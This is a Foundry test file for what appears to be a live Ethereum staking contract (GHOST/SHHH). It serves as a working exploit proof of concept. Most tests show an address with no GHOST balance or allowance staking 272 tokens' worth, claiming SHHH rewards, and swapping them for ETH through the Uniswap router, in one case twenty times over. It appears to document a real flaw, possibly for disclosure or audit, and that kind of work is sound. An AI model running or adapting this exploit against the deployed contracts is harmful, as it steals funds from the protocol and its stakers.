// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
import "forge-std/Test.sol";

interface IERC20 { function balanceOf(address) external view returns (uint256); function approve(address,uint256) external returns (bool); }
interface IGhost is IERC20 { function allowedFragments(address,address) external view returns (uint256); }
interface IRD {
    function stakeGhost(uint256) external;
    function claimGhostRewards(uint256) external;
    function claimAllGhostRewards() external;
    function ghostStakeCount(address) external view returns (uint32);
    function getTotalEarnedGhostRewards(address) external view returns (uint256);
    function getTotalCurrentStaked() external view returns (uint256);
}
interface IRouter { function swapExactTokensForETHSupportingFeeOnTransferTokens(uint,uint,address[] calldata,address,uint) external; }

contract SilentLiveTest is Test {
    address constant RD = 0xEc9d072e09641FB70Ac8B7B5Cda6217D0c517398;
    address constant GHOST = 0x15Acb6Cfff11FB49ac81c686A60fE2db3b6596AE;
    address constant SHHH = 0x3F9EBc26a5B327C2982Ec0A80C5BdAd589D59EF0;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    address constant LIVE = 0x89b7554A6447846817cE1739A84cFCe352841330;
    address constant OLD_RD = 0x5FE657e51564ABb0083A30BB749C89DF8D60aC2f;
    uint256 constant MAX = 272_000_000_000_000_000_000;
    IRD rd = IRD(RD);
    IGhost ghost = IGhost(GHOST);
    IERC20 shhh = IERC20(SHHH);

    function test_live_state() public {
        assertEq(ghost.balanceOf(LIVE), 0);
        assertEq(ghost.allowedFragments(LIVE, RD), 0);
        assertEq(rd.ghostStakeCount(LIVE), 1);
        assertGt(rd.getTotalEarnedGhostRewards(LIVE), 160_000e18);
        assertEq(rd.getTotalCurrentStaked(), 272000000037906692000);
    }

    function test_negative_no_stake_and_old_rd() public {
        address attacker = address(0xBEEF);
        assertEq(rd.ghostStakeCount(attacker), 0);
        vm.warp(block.timestamp + 1 days);
        assertEq(rd.getTotalEarnedGhostRewards(attacker), 0);
        vm.prank(attacker);
        vm.expectRevert();
        rd.claimGhostRewards(0);
        vm.prank(attacker);
        vm.expectRevert();
        IRD(OLD_RD).stakeGhost(MAX);
    }

    function test_single_stake_1day() public {
        address attacker = address(0xCAFE);
        vm.prank(attacker); rd.stakeGhost(MAX);
        assertEq(ghost.balanceOf(attacker), 0);
        assertEq(ghost.allowedFragments(attacker, RD), 0);
        vm.warp(block.timestamp + 1 days);
        uint256 pending = rd.getTotalEarnedGhostRewards(attacker);
        vm.prank(attacker); rd.claimGhostRewards(0);
        uint256 claimed = shhh.balanceOf(attacker);
        assertApproxEqAbs(claimed, pending, 1);
        vm.startPrank(attacker);
        shhh.approve(ROUTER, claimed);
        address[] memory path = new address[](2); path[0]=SHHH; path[1]=WETH;
        uint256 before = attacker.balance;
        IRouter(ROUTER).swapExactTokensForETHSupportingFeeOnTransferTokens(claimed, 0, path, attacker, block.timestamp);
        assertGt(attacker.balance - before, 0);
        vm.stopPrank();
    }

    function test_20stakes_7days_claimall_sell() public {
        address attacker = address(0xA11CE);
        for (uint i=0;i<20;i++) { vm.prank(attacker); rd.stakeGhost(MAX); }
        assertEq(ghost.balanceOf(attacker), 0);
        assertEq(rd.ghostStakeCount(attacker), 20);
        vm.warp(block.timestamp + 7 days);
        uint256 pending = rd.getTotalEarnedGhostRewards(attacker);
        vm.prank(attacker); rd.claimAllGhostRewards();
        uint256 claimed = shhh.balanceOf(attacker);
        assertApproxEqAbs(claimed, pending, 1);
        vm.startPrank(attacker);
        shhh.approve(ROUTER, claimed);
        address[] memory path = new address[](2); path[0]=SHHH; path[1]=WETH;
        uint256 before = attacker.balance;
        IRouter(ROUTER).swapExactTokensForETHSupportingFeeOnTransferTokens(claimed, 0, path, attacker, block.timestamp);
        assertGt(attacker.balance - before, 0);
        vm.stopPrank();
    }
}
